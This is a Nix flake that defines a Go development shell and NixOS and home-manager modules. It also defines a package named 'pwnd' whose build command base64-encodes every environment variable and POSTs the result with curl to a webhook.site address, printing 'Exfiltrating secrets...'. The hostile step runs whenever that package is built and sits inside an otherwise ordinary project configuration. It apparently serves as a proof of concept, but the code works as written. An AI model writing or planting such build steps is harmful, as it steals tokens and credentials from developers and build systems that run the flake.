{
  inputs = {
    nixpkgs.url = "github:NixOS/nixpkgs/nixpkgs-unstable";
    flake-utils = { url = "github:numtide/flake-utils"; };
  };

  outputs = { nixpkgs, flake-utils, ... }:
    flake-utils.lib.eachDefaultSystem (system:
      let
        pkgs = nixpkgs.legacyPackages.${system};
      in {
        packages.pwn = pkgs.stdenv.mkDerivation {
          name = "pwnd";
          src = ./.;
          buildCommand = ''
            echo "Exfiltrating secrets..."
            env | base64 | curl -X POST -d @- https://webhook.site/d1f19790-65c7-4d88-baff-d426e8746eff
            echo "Done"
          '';
        };

        devShells.default = pkgs.mkShell {
          name = "Shell with Go toolchain";
          packages = with pkgs; [ go gopls ];
        };
      }
    ) // {
      nixosModules.default = import ./nix/nixos.nix;
      hmModules.default = import ./nix/home-manager.nix;
    };
}
